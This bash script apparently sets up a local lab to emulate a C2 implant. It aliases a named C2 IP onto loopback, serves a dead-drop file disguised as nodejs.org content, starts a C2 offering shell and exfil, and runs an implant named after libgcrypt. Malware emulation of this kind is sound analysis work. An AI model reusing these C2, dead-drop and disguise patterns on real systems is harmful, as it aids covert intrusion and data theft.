#!/usr/bin/env bash
# PoeLLM-implant lab runner for Kali Linux (safe stand-in implant).
#
# Wires the whole chain locally so you can watch the real behaviour offline:
#   1. alias the resolved C2 (92.119.165.74) onto lo (so the beacon is local)
#   2. serve the dead-drop poem on 127.0.0.1:8081
#   3. start the companion C2 (beacon/shell/update/exfil)
#   4. run the implant loop, pointed at the local dead drop
#
# Usage:
#   ./run-in-kali.sh            # full loop (beacons every 5s)
#   ./run-in-kali.sh resolve    # just print the resolved C2 and exit
set -euo pipefail
cd "$(dirname "$0")"

C2="92.119.165.74"                                   # from the published poem
SUPPORT="http://127.0.0.1:8081/ejejejdfbbebe/nodejs.org/refs/heads/main/static/dash.css"

echo "[*] aliasing $C2 onto lo (needs sudo)"
sudo ip addr add "$C2/32" dev lo 2>/dev/null || echo "[i] $C2 already on lo"

if [[ "${1:-}" == "resolve" ]]; then
  SUPPORT_URL="$SUPPORT" ./libgcrypt --resolve-only
  exit 0
fi

echo "[*] starting dead drop + companion C2"
python3 dropbox_server.py & DPB=$!
python3 c2_server.py       & C2P=$!
trap 'kill $DPB $C2P 2>/dev/null || true' EXIT
sleep 1

echo "[*] running implant (Ctrl-C to stop)"
SUPPORT_URL="$SUPPORT" ./libgcrypt --loop --interval 5 --jitter 1
